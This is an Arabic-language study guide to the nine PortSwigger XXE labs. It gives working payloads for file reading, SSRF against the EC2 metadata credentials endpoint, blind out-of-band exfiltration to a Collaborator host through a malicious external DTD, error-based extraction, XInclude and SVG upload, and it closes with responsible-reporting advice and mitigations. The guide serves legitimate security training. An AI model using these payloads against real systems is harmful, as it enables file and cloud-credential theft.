سأقدم لك ملاحظة منظمة عن مختبرات XXE في PortSwigger (9 مختبرات)، مصنفة حسب **آلية الاستغلال**، مع الحمولة النموذجية وشرح مبسط لما تفعله كل حمولة، لتتمكن من مراجعتها بسرعة وفهم المنطق وراء كل حل.

### 📝 ملاحظاتك الكاملة عن مختبرات XXE في PortSwigger

**1. Exploiting XXE using external entities to retrieve files (استرجاع الملفات - In-band)**
*   **الجوهر**: التطبيق يعرض قيم XML غير المتوقعة في الاستجابة. يمكنك تعريف كيان خارجي يقرأ ملفًا من الخادم وعرضه مباشرة.
*   **الحمولة**:
    ```xml
    <?xml version="1.0" encoding="UTF-8"?>
    <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
    <stockCheck><productId>&xxe;</productId></stockCheck>
    ```
*   **ماذا تفعل**: يعرّف كيانًا باسم `xxe` يشير إلى ملف `/etc/passwd` عبر `file://`. عند استبدال `productId` بالكيان `&xxe;`، يقرأ المحلل محتوى الملف ويعرضه في الاستجابة.

**2. Exploiting XXE to perform SSRF attacks (SSRF عبر XXE)**
*   **الجوهر**: بدلاً من قراءة ملف محلي، يمكنك توجيه الكيان الخارجي إلى عنوان URL داخلي (مثل خدمة EC2 metadata) لجعل الخادم يرسل طلبًا نيابة عنك.
*   **الحمولة**:
    ```xml
    <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"> ]>
    <stockCheck><productId>&xxe;</productId></stockCheck>
    ```
*   **ماذا تفعل**: الكيان `xxe` يشير إلى نقطة نهاية EC2 metadata الداخلية (`169.254.169.254`). عندما يحلل الخادم XML، يرسل طلب HTTP داخلي إلى هذا العنوان، ويعيد محتوى الاستجابة (الذي يحتوي على مفاتيح IAM) في استجابة التطبيق.

**3. Blind XXE with out-of-band interaction via XML parameter entities (تفاعل OOB عبر كيانات المعاملات)**
*   **الجوهر**: التطبيق لا يعرض نتيجة التحليل (blind)، ويحظر الكيانات الخارجية العادية. الحل هو استخدام **كيانات المعاملات (Parameter Entities)** `%` لإجبار الخادم على إرسال طلب DNS/HTTP إلى خادمك (Burp Collaborator).
*   **الحمولة**:
    ```xml
    <!DOCTYPE stockCheck [<!ENTITY % xxe SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN"> %xxe; ]>
    ```
*   **ماذا تفعل**: يعرّف كيان معامل `%xxe` يشير إلى نطاق Collaborator الخاص بك، ثم يستدعيه بـ `%xxe;`. عندما يحلل الخادم XML، يرسل طلب DNS وHTTP إلى خادمك، مما يؤكد وجود XXE حتى لو لم تظهر النتيجة في الصفحة.

**4. Exploiting blind XXE to exfiltrate data using a malicious external DTD (تسريب البيانات عبر DTD خارجي خبيث)**
*   **الجوهر**: Blind XXE، لكن الهدف هو **تسريب محتوى ملف** (مثل `/etc/hostname`) إلى خادمك. تحتاج إلى استضافة ملف DTD خارجي خبيث يستخدم كيانات معاملات متداخلة لقراءة الملف وإرساله في طلب HTTP.
*   **الحمولة (ملف DTD على خادمك)**:
    ```xml
    <!ENTITY % file SYSTEM "file:///etc/hostname">
    <!ENTITY % eval "<!ENTITY % exfil SYSTEM 'http://BURP-COLLABORATOR-SUBDOMAIN/?x=%file;'>">
    %eval;
    %exfil;
    ```
*   **الحمولة (في طلب الضحية)**:
    ```xml
    <!DOCTYPE foo [<!ENTITY % xxe SYSTEM "YOUR-DTD-URL"> %xxe;]>
    ```
*   **ماذا تفعل**: ملف DTD الخارجي يقرأ `/etc/hostname` في كيان `%file`، ثم يستخدمه في بناء عنوان URL (`?x=%file;`) وإرساله إلى Collaborator. عندما يستورد الخادم DTD الخاص بك، يرسل محتوى الملف في طلب HTTP إلى خادمك.

**5. Exploiting blind XXE to retrieve data via error messages (استرجاع البيانات عبر رسائل الخطأ)**
*   **الجوهر**: Blind XXE، لكن بدلاً من OOB، تجعل الخادم يحاول تحميل مسار ملف غير صالح يحتوي على محتوى الملف المستهدف، مما يؤدي إلى ظهور رسالة خطأ تحتوي على البيانات.
*   **الحمولة (ملف DTD على خادمك)**:
    ```xml
    <!ENTITY % file SYSTEM "file:///etc/passwd">
    <!ENTITY % eval "<!ENTITY % exfil SYSTEM 'file:///invalid/%file;'>">
    %eval;
    %exfil;
    ```
*   **الحمولة (في طلب الضحية)**: نفس النمط: `<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "YOUR-DTD-URL"> %xxe;]>`
*   **ماذا تفعل**: يقرأ `/etc/passwd` في `%file`، ثم يحاول فتح مسار `file:///invalid/<محتوى الملف>`. يفشل الفتح ويظهر خطأ يحتوي على محتوى `/etc/passwd` في استجابة الخادم.

**6. Exploiting XXE to retrieve data by repurposing a local DTD (إعادة استخدام DTD محلي)**
*   **الجوهر**: عندما لا يمكنك استضافة DTD خارجي (أو لا يمكنك الوصول إليه)، يمكنك **إعادة تعريف كيان موجود في DTD محلي على الخادم** (مثل `docbookx.dtd` في أنظمة GNOME) لتحفيز رسالة خطأ تحتوي على البيانات.
*   **الحمولة**:
    ```xml
    <!DOCTYPE message [
      <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
      <!ENTITY % ISOamso '
        <!ENTITY % file SYSTEM "file:///etc/passwd">
        <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
        %eval;
        %error;
      '>
      %local_dtd;
    ]>
    ```
*   **ماذا تفعل**: يستورد DTD المحلي `docbookx.dtd`، ثم يعيد تعريف الكيان `ISOamso` (الموجود في ذلك DTD) بمحتوى خبيث يقرأ `/etc/passwd` ويحفز خطأً يحتوي على البيانات.

**7. Exploiting XInclude to retrieve files (استغلال XInclude)**
*   **الجوهر**: لا تتحكم في مستند XML بالكامل (مدخلاتك تُدرج داخل مستند يُحلل لاحقًا). لا يمكنك تعريف `DOCTYPE`، لكن يمكنك استخدام **XInclude** لتضمين ملف خارجي في المستند.
*   **الحمولة**:
    ```xml
    <foo xmlns:xi="http://www.w3.org/2001/XInclude">
      <xi:include parse="text" href="file:///etc/passwd"/>
    </foo>
    ```
*   **ماذا تفعل**: `xi:include` يوجه المحلل لتضمين محتوى `/etc/passwd` في المكان المحدد. `parse="text"` يجعله يعامل الملف كنص خام (لأن `/etc/passwd` ليس XML صالحًا)، ويظهر المحتوى في الاستجابة.

**8. Exploiting XXE via image file upload (استغلال XXE عبر تحميل الصور)**
*   **الجوهر**: التطبيق يسمح بتحميل صور SVG (وهي مستندات XML) ويعالجها باستخدام مكتبة Apache Batik. يمكنك تضمين كيان خارجي داخل ملف SVG لقراءة ملف من الخادم وعرضه داخل الصورة.
*   **الحمولة (ملف SVG)**:
    ```xml
    <?xml version="1.0" standalone="yes"?>
    <!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]>
    <svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg">
      <text font-size="16" x="0" y="16">&xxe;</text>
    </svg>
    ```
*   **ماذا تفعل**: يعرّف كيانًا `xxe` يقرأ `/etc/hostname`، ويضعه داخل وسم `<text>` في SVG. عند معالجة الصورة، تعرض مكتبة Batik محتوى الملف كجزء من الصورة.

**9. (مكمل للمختبر 4) Exploiting blind XXE to exfiltrate data using a malicious external DTD**
*   هذا هو المختبر الذي شرحناه في النقطة 4. قد يظهر كرقم منفصل في بعض القوائم، لكنه يغطي نفس الآلية (تسريب OOB عبر DTD خارجي). إذا كنت قد حللت المختبر 4، فقد غطيت هذا المفهوم.

### 💡 ملخص سريع لأنواع XXE

| النوع | متى تستخدمه | المفتاح |
| :--- | :--- | :--- |
| **In-band** | التطبيق يعرض النتيجة | `<!ENTITY xxe SYSTEM "file://...">` |
| **SSRF** | تريد الوصول لخدمات داخلية | `SYSTEM "http://internal-ip/..."` |
| **Blind OOB** | لا تظهر النتيجة، لكن يمكنك استقبال طلبات | كيانات معاملات `%` + Collaborator |
| **Blind Error** | لا تظهر النتيجة، لكن تظهر أخطاء | DTD خارجي يحفز خطأً يحتوي على البيانات |
| **Local DTD** | لا يمكنك استضافة DTD خارجي | إعادة تعريف كيان في DTD محلي |
| **XInclude** | لا تتحكم في `DOCTYPE` | `<xi:include parse="text" href="file://..."/>` |
| **File Upload** | التطبيق يعالج SVG/XML | تضمين الكيان داخل SVG |

**تذكير أساسي**: جوهر XXE هو **إقناع محلل XML بتحميل كيانات خارجية**. كل آلية حماية (حظر الكيانات العادية، عدم عرض النتيجة، منع DTD خارجي) تحاول تقييد هذا التحميل. مهمتك هي إيجاد **الطريقة التي لا يزال المحلل يسمح بها بتحميل مورد خارجي**، سواء كان ملفًا محليًا، أو عنوان URL داخليًا، أو حتى DTD محلي على الخادم.

---

## ✅ حد التوقف وإثبات الضرر للتقرير (Safe PoC & When to Stop)

* **متى تتوقف فوراً (Stop Condition):**
  * توقف بمجرد إثبات معالجة الكيان الخارجي عبر تفاعل DNS/HTTP إلى نطاق تملكه أنت أو قراءة ملف نظام غير حساس ومصرح به كإثبات فقط.
  * **لا** تقرأ مفاتيح سرية، أو ملفات مستخدمين، أو بيانات إنتاج حساسة، ولا تهاجم خدمات داخلية.
* **أقل دليل مطلوب لقبول التقرير (Minimal Proof for Triage):**
  * طلب واستجابة HTTP (بعد تنقيح بيانات الجلسة) توضح نقطة النهاية التي تقبل XML.
  * سجل OAST/Collaborator أو لقطة شاشة تُظهر الدليل الأدنى دون بيانات حساسة.
* **ملاحظة لإغلاق التقرير (Impact & Fix):**
  * اقترح تعطيل DTD والكيانات الخارجية (External Entities / XInclude) في إعدادات محلل XML وتحديث المكتبات.
